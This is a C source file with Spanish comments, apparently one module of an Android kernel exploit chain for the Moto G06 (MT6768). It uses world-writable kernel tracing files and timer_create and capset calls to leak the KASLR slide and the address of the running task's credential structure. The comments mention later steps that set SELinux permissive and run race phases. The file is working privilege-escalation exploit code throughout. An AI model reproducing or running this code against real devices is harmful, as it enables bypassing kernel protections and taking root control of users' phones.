/*
 * lagos_leak.c -- capa de leak SIN kprobes para lagos (moto g06, MT6768)
 *
 * En lagos /sys/kernel/tracing/kprobe_events no es accesible para shell
 * (SELinux: getattr denegado, el modo se ve como -?????????), pero esto sí:
 *   - events/kmem/rss_stat/trigger      0666  (canal arm, igual que miro)
 *   - events/kmem/rss_stat/enable       0666
 *   - trace / tracing_on / buffer_size  0666
 *   - per_cpu/cpuN/trace_pipe_raw       legible (grupo readtracefs, gid 3012)
 *
 * Eventos presentes en el grupo kmem de lagos (verificado en dispositivo):
 *   kmem_cache_alloc, kmem_cache_free, kmalloc, kfree, mm_page_alloc,
 *   mm_page_free, rss_stat, ...  -- NO existe kmem_cache_alloc_node, así que
 *   la asignación de task_struct (copy_process -> kmem_cache_alloc_node) es
 *   invisible. Por eso aquí sólo hay slide y cred; el leak de task_struct
 *   se hace con la ruta kprobe original DESPUÉS de dejar SELinux permissive
 *   (plant --target selinux sólo necesita el slide).
 *
 * Sustitución de los kprobes de miro:
 *
 *   slide  (kprobe __arm64_sys_getpid ip=%pc)
 *     -> registros kmem:kmem_cache_alloc emitidos por NUESTRO tid.
 *        call_site = <site>_link + slide. Fuentes con votos masivos:
 *        timer_create (do_timer_create+0xa8, 264 B) y
 *        capget/capset (prepare_creds+0x24, req=184 alloc=192).
 *        VALIDADO en dispositivo: ambos sites dan el mismo slide.
 *
 *   cred   (kprobe __set_task_comm +0x820(%x0))
 *     -> setresuid(-1,-1,-1) NO sirve en este kernel: __sys_setresuid tiene
 *        salida temprana cuando no cambia nada (0xccc98: mov x0,xzr; ret).
 *        En su lugar: capset() con los caps actuales (idénticos) ->
 *        prepare_creds() + commit_creds() incondicionales. El último
 *        record es task->cred vigente.
 *
 * Formato verificado byte a byte sobre trace_pipe_raw real (6.6):
 *   [rb header var][trace_entry 8B: u16 type,u8 flags,u8 preempt,s32 pid]
 *   [call_site 8B][ptr 8B][bytes_req 8B][bytes_alloc 8B][gfp 8B]
 *   [node s32][accounted u8] -> pad a múltiplo de 4.
 *   El escaneo es byte a byte; pid está en call_site-4.
 *
 * KASLR: el slide de este build NO es 2MiB-alineado (medido 0x243fc80000,
 * alineado a 64KiB) -- no usar la comprobación de 2MiB de miro.
 */

#include "miro.h"

#include <fcntl.h>
#include <sched.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <time.h>

/* aarch64 genérico: capget=90, capset=91 (bionic no exporta SYS_capset) */
#define LAGOS_SYS_CAPGET 90
#define LAGOS_SYS_CAPSET 91

/* CPU al que nos fijamos durante slide/cred: concentra nuestros records */
#define LAGOS_PIN_CPU 2

extern uint64_t g_slide;

static uint64_t at(uint64_t link)
{
	return link + g_slide;
}

/* ------------------------------------------------------------------ scan */

struct lagos_stat {
	unsigned records;	/* records que pasan todos los filtros */
	unsigned site_hits;	/* hits de site (o de pid en modo slide) */
	unsigned pid_bad;
	unsigned payload_bad;
};

/*
 * Escanea records con call_site == want_site. Si want_pid >= 0 exige
 * trace_entry.pid == want_pid; si want_pid < 0 acepta cualquier pid.
 * Si want_site == 0 escanea por pid y devuelve los call_site (modo slide).
 */
static int lagos_scan(const uint8_t *buf, size_t used, uint64_t want_site,
		      long want_pid, uint64_t *out, int cap,
		      struct lagos_stat *st)
{
	size_t off = 0;
	int n = 0;		/* total de matches (retornamos esto) */
	int stored = 0;		/* escritos en out[] (limitado por cap) */

	if (st)
		memset(st, 0, sizeof(*st));

	while (off + 8 + 24 <= used) {
		int32_t pid;
		uint64_t cs, ptr, req, alloc;

		memcpy(&cs, buf + off, 8);

		/* pid vive en trace_entry+4, justo antes de call_site */
		if (off < 4) {
			off++;
			continue;
		}
		memcpy(&pid, buf + off - 4, 4);

		if (want_site && cs != want_site) {
			off++;
			continue;
		}
		if (!want_site && (pid != want_pid || !is_kptr4(cs))) {
			off++;
			continue;
		}

		if (st)
			st->site_hits++;

		memcpy(&ptr, buf + off + 8, 8);
		memcpy(&req, buf + off + 16, 8);
		memcpy(&alloc, buf + off + 24, 8);

		if (want_site) {
			if (!is_kptr(ptr)) {
				if (st)
					st->payload_bad++;
				off += 8;
				continue;
			}
			if (want_pid >= 0 && pid != want_pid) {
				if (st)
					st->pid_bad++;
				off += 8;
				continue;
			}
			/* validación de payload por tamaño conocido */
			if (want_site == at(MIRO_LINK_TIMER)) {
				if (req != MIRO_KITIMER_BYTES ||
				    alloc != MIRO_KITIMER_BYTES) {
					if (st)
						st->payload_bad++;
					off += 8;
					continue;
				}
			} else if (want_site == at(MIRO_LINK_CRED)) {
				/* struct cred = 184 B, slab objsize = 192 B */
				if (req != MIRO_CRED_BYTES ||
				    alloc != MIRO_CRED_SLAB_OBJSIZE) {
					if (st)
						st->payload_bad++;
					off += 8;
					continue;
				}
			}
			if (st)
				st->records++;
			if (stored < cap)
				out[stored++] = ptr;
			n++;
		} else {
			/* modo slide: out[] recibe call_site */
			if (st)
				st->records++;
			if (stored < cap)
				out[stored++] = cs;
			n++;
		}

		off += 8;	/* evita matches solapados */
	}
	return n;
}

/*
 * Lee y escanea TODOS los CPUs. Devuelve el total de records que
 * pasaron los filtros; out[] acumula entre CPUs.
 */
static int lagos_scan_cpu(int cpu, uint64_t want_site, long want_pid,
			  uint64_t *out, int cap, size_t per_cpu_cap,
			  struct lagos_stat *st)
{
	uint8_t *buf = NULL;
	ssize_t got = raw_read_cpu(cpu, &buf, per_cpu_cap);
	int n = 0;

	LOG("[lagos] cpu%d raw=%zd bytes", cpu, got);
	if (got > 0)
		n = lagos_scan(buf, (size_t)got, want_site, want_pid,
			       out, cap, st);
	free(buf);
	return n;
}

static int lagos_scan_all_cpus(uint64_t want_site, long want_pid,
			       uint64_t *out, int cap, size_t per_cpu_cap,
			       struct lagos_stat *st_total)
{
	int ncpu = cpu_count();
	int cpu, n = 0;

	if (st_total)
		memset(st_total, 0, sizeof(*st_total));

	for (cpu = 0; cpu < ncpu; cpu++) {
		struct lagos_stat st;

		memset(&st, 0, sizeof(st));
		n += lagos_scan_cpu(cpu, want_site, want_pid,
				    out + n, cap - n > 0 ? cap - n : 0,
				    per_cpu_cap, &st);
		if (st_total) {
			st_total->records += st.records;
			st_total->site_hits += st.site_hits;
			st_total->pid_bad += st.pid_bad;
			st_total->payload_bad += st.payload_bad;
		}
	}
	return n;
}

struct cap_hdr {
	uint32_t version;
	int32_t pid;
};
struct cap_dat {
	uint32_t eff, prm, inh;
};

/* ------------------------------------------------------------------ slide */

static int lagos_slide_once(uint64_t *slide_out)
{
	enum { ROUNDS = 12, PER_ROUND = 8 };
	timer_t ids[ROUNDS * PER_ROUND];
	struct sigevent ev;
	struct cap_hdr h = { 0x20080522, 0 };
	struct cap_dat d[2];
	int i, made = 0, rc = -ENOENT;
	struct slide_cand {
		uint64_t slide;
		int votes;
	} tab[64];
	int ntab = 0;
	struct slide_cand best = { 0, 0 };
	long self = (long)syscall(SYS_gettid);

	/*
	 * El evento puede no estar habilitado todavía: el trigger
	 * enable_event sólo se ejecuta cuando rss_stat dispara, y el
	 * umbral por-tarea puede no cruzarse con kicks pequeños.
	 *
	 * Ronda de verificación: creamos records nuestros y comprobamos
	 * que de verdad llegan al raw antes de lanzar la tanda completa.
	 * Si no llegan, kick más agresivo y reintento (hasta 6 veces).
	 */
	if (buffer_set_kb(4096))
		ERR("[lagos] buffer_set_kb(4096) falló");
	else
		LOG("[lagos] buffer 4MB listo");

	if (ev_arm("kmem", "kmem_cache_alloc")) {
		ERR("[lagos] no se pudo armar kmem_cache_alloc");
		return -EIO;
	}

	memset(&ev, 0, sizeof(ev));
	ev.sigev_notify = SIGEV_NONE;

	{
		int warm;

		for (warm = 0; warm < 6; warm++) {
			timer_t w[8];
			int seen;
			struct lagos_stat st;

			kick_rss(64);	/* dispara rss_stat -> enable_event */

			(void)tracing_set(0);
			(void)trace_clear();
			(void)tracing_set(1);

			for (i = 0; i < 8; i++) {
				if (timer_create(CLOCK_THREAD_CPUTIME_ID,
						 &ev, &w[i]))
					break;
				(void)syscall(LAGOS_SYS_CAPSET, &h, d);
			}
			usleep(30000);
			(void)tracing_set(0);

			/* sólo el CPU fijado: los records nuestros están ahí */
			seen = lagos_scan_cpu(LAGOS_PIN_CPU, 0, self, NULL, 0,
					      2U << 20, &st);
			LOG("[lagos-slide] warm %d: %d records nuestros "
			    "(hits=%u pid_bad=%u payload_bad=%u)",
			    warm, seen, st.site_hits, st.pid_bad,
			    st.payload_bad);
			if (seen > 0)
				break;
			kick_rss(256);	/* empuja el umbral rss en serio */
		}
	}

	(void)tracing_set(0);
	(void)trace_clear();
	(void)tracing_set(1);

	if (syscall(LAGOS_SYS_CAPGET, &h, d) == 0) {
		for (i = 0; i < ROUNDS; i++) {
			int k;

			kick_rss(64);
			for (k = 0; k < PER_ROUND; k++) {
				if (timer_create(CLOCK_THREAD_CPUTIME_ID,
						 &ev, &ids[made]))
					break;
				made++;
			}
			(void)syscall(LAGOS_SYS_CAPSET, &h, d);
			usleep(20000);
		}
	}

	(void)tracing_set(0);

	for (i = 0; i < made; i++)
		timer_delete(ids[i]);

	/*
	 * Escaneo del CPU fijado (todos nuestros records caen ahí).
	 * El buffer se conserva: el cross-check de cred corre sobre el
	 * MISMO volcado (releer trace_pipe_raw consume los records).
	 */
	{
		uint8_t *buf = NULL;
		ssize_t got = raw_read_cpu(LAGOS_PIN_CPU, &buf, 4U << 20);
		size_t off;

		LOG("[lagos-slide] main scan cpu%d raw=%zd", LAGOS_PIN_CPU,
		    got);
		if (got > 0) {
			off = 0;
			while (off + 8 + 24 <= (size_t)got) {
				int32_t pid;
				uint64_t cs;

				memcpy(&cs, buf + off, 8);
				if (off >= 4) {
					memcpy(&pid, buf + off - 4, 4);
					if (pid == self && is_kptr4(cs)) {
						uint64_t cand[3];
						int k, j;

						cand[0] = cs -
							  MIRO_LINK_TIMER;
						cand[1] = cs -
							  MIRO_LINK_TASK_ALLOC;
						cand[2] = cs - MIRO_LINK_CRED;
						for (k = 0; k < 3; k++) {
							/*
							 * Sólo candidatos
							 * alineados a 64KiB:
							 * el slide KASLR real
							 * lo es; los sites
							 * extraños producen
							 * valores con bits
							 * bajos aleatorios.
							 */
							if (cand[k] & 0xffffULL)
								continue;
							for (j = 0; j < ntab;
							     j++) {
								if (tab[j].slide ==
								    cand[k]) {
									tab[j].votes++;
									break;
								}
							}
							if (j == ntab &&
							    ntab < 64) {
								tab[ntab].slide =
									cand[k];
								tab[ntab].votes =
									1;
								ntab++;
							}
						}
					}
				}
				off += 8;
			}
		}

		ev_disarm("kmem", "kmem_cache_alloc");

		for (i = 0; i < ntab; i++)
			if (tab[i].votes > best.votes)
				best = tab[i];

		LOG("[lagos-slide] candidatos=%d mejor=0x%" PRIx64
		    " votos=%d (timers=%d)", ntab, best.slide, best.votes,
		    made);

		if (best.votes < 16) {
			ERR("[lagos] slide sin consenso (%d votos de %d "
			    "timers)", best.votes, made);
			{
				int dfd = open("/data/local/tmp/khlmain.bin",
					       O_WRONLY | O_CREAT | O_TRUNC,
					       0666);

				if (dfd >= 0) {
					(void)write(dfd, buf, (size_t)got);
					close(dfd);
					ERR("[lagos] raw volcado a "
					    "khlmain.bin (%zd bytes)", got);
				}
			}
			free(buf);
			return -ENOENT;
		}
		/* KASLR de este build: alineado a 64KiB, NO a 2MiB */
		if (best.slide & 0xffffULL) {
			ERR("[lagos] slide 0x%" PRIx64
			    " no es 64KiB alineado", best.slide);
			free(buf);
			return -EINVAL;
		}

		/*
		 * Cross-check sobre el MISMO buffer: los 12 capset de la
		 * ronda main dejaron records prepare_creds+0x24 con nuestro
		 * tid; con el slide correcto deben aparecer aquí.
		 */
		g_slide = best.slide;	/* at() ya usa el slide correcto */
		{
			struct lagos_stat st;

			i = lagos_scan(buf, (size_t)got,
				       best.slide + MIRO_LINK_CRED, self,
				       NULL, 0, &st);
			LOG("[lagos-slide] cross-check cred site: %d "
			    "records (hits=%u payload_bad=%u)", i,
			    st.site_hits, st.payload_bad);
			if (i <= 0) {
				ERR("[lagos] cross-check cred sin records: "
				    "slide dudoso");
				free(buf);
				return -ENOENT;
			}
		}

		g_slide = best.slide;
		*slide_out = best.slide;
		rc = 0;

		free(buf);
		return rc;
	}
}

int lagos_slide(uint64_t *slide_out)
{
	int attempt;
	cpu_set_t pin, saved;
	int rc = -ENOENT;

	/* fijar a LAGOS_PIN_CPU durante todo el slide; restaurar al salir */
	CPU_ZERO(&saved);
	if (sched_getaffinity(0, sizeof(saved), &saved) != 0)
		CPU_ZERO(&saved);
	CPU_ZERO(&pin);
	CPU_SET(LAGOS_PIN_CPU, &pin);
	(void)sched_setaffinity(0, sizeof(pin), &pin);

	for (attempt = 1; attempt <= 3; attempt++) {
		uint64_t s = 0;

		if (lagos_slide_once(&s) == 0) {
			*slide_out = s;
			rc = 0;
			break;
		}
		if (attempt < 3)
			LOG("[lagos-slide] intento %d falló, reintentando",
			    attempt);
	}

	if (saved.__bits[0])
		(void)sched_setaffinity(0, sizeof(saved), &saved);
	return rc;
}

/* ------------------------------------------------------------------ cred */

int lagos_cred(uint64_t slide, uint64_t *cred_out)
{
	struct cap_hdr h = { 0x20080522, 0 };
	struct cap_dat d[2];
	uint64_t *hits = calloc(64, sizeof(*hits));
	struct lagos_stat st;
	int n, round;
	long self = (long)syscall(SYS_gettid);
	uint64_t site;
	cpu_set_t pin;
	cpu_set_t saved;

	if (!hits)
		return -ENOMEM;

	/*
	 * Fijamos el proceso a una CPU: el "último record" debe ser el
	 * cred VIGENTE (los creds anteriores los libera commit_creds),
	 * y el orden temporal sólo se conserva dentro de un mismo CPU.
	 */
	CPU_ZERO(&saved);
	if (sched_getaffinity(0, sizeof(saved), &saved) != 0)
		CPU_ZERO(&saved);
	CPU_ZERO(&pin);
	CPU_SET(LAGOS_PIN_CPU, &pin);
	(void)sched_setaffinity(0, sizeof(pin), &pin);

	g_slide = slide;
	site = slide + MIRO_LINK_CRED;

	if (buffer_set_kb(4096))
		ERR("[lagos] buffer_set_kb(4096) falló");

	if (ev_arm("kmem", "kmem_cache_alloc")) {
		ERR("[lagos] no se pudo armar kmem_cache_alloc");
		free(hits);
		return -EIO;
	}

	if (syscall(LAGOS_SYS_CAPGET, &h, d) == 0) {
		for (round = 0; round < 3; round++) {
			int k;

			(void)tracing_set(0);
			(void)trace_clear();
			(void)tracing_set(1);

			for (k = 0; k < 12; k++)
				(void)syscall(LAGOS_SYS_CAPSET, &h, d);
			usleep(30000);
			(void)tracing_set(0);

			/* ¿llegaron records? mirada rápida al raw */
			n = lagos_scan_all_cpus(site, self, NULL, 0,
						2U << 20, NULL);
			if (n > 0)
				break;
			kick_rss(256);
		}
	}

	/*
	 * Ronda final: buffer limpio y secuencia completa; el ÚLTIMO
	 * record es task->cred vigente (capset hace commit siempre que
	 * cap_capset no falle, y con valores idénticos no falla).
	 */
	(void)tracing_set(0);
	(void)trace_clear();
	(void)tracing_set(1);

	if (syscall(LAGOS_SYS_CAPGET, &h, d) == 0) {
		int k;

		for (k = 0; k < 12; k++)
			(void)syscall(LAGOS_SYS_CAPSET, &h, d);
	}

	(void)tracing_set(0);

	n = 0;
	memset(&st, 0, sizeof(st));
	n = lagos_scan_all_cpus(site, self, hits, 64, 4U << 20, &st);

	ev_disarm("kmem", "kmem_cache_alloc");

	LOG("[lagos-cred] site_hits=%u pid_bad=%u payload_bad=%u match=%d",
	    st.site_hits, st.pid_bad, st.payload_bad, n);

	if (n <= 0) {
		ERR("[lagos] cred: sin records");
		free(hits);
		return -ENOENT;
	}

	*cred_out = hits[n - 1];
	LOG("[lagos-cred] cred objeto = 0x%" PRIx64 " (uid@+0x%x)",
	    *cred_out, MIRO_CRED_UID);

	/* restaura la afinidad original para las fases de carrera */
	if (saved.__bits[0])
		(void)sched_setaffinity(0, sizeof(saved), &saved);

	free(hits);
	return 0;
}
